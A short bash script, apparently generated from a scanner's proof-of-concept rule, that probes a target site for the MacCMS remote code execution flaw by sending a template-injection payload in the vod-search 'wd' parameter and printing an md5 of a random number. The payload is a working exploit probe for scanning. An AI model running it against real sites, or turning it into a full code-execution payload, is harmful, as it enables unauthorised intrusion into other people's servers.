#!/bin/bash
# Converted from pocs\maccms-rce.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?m=vod-search&wd={if-A:printf(md5($r))}{endif-A}"
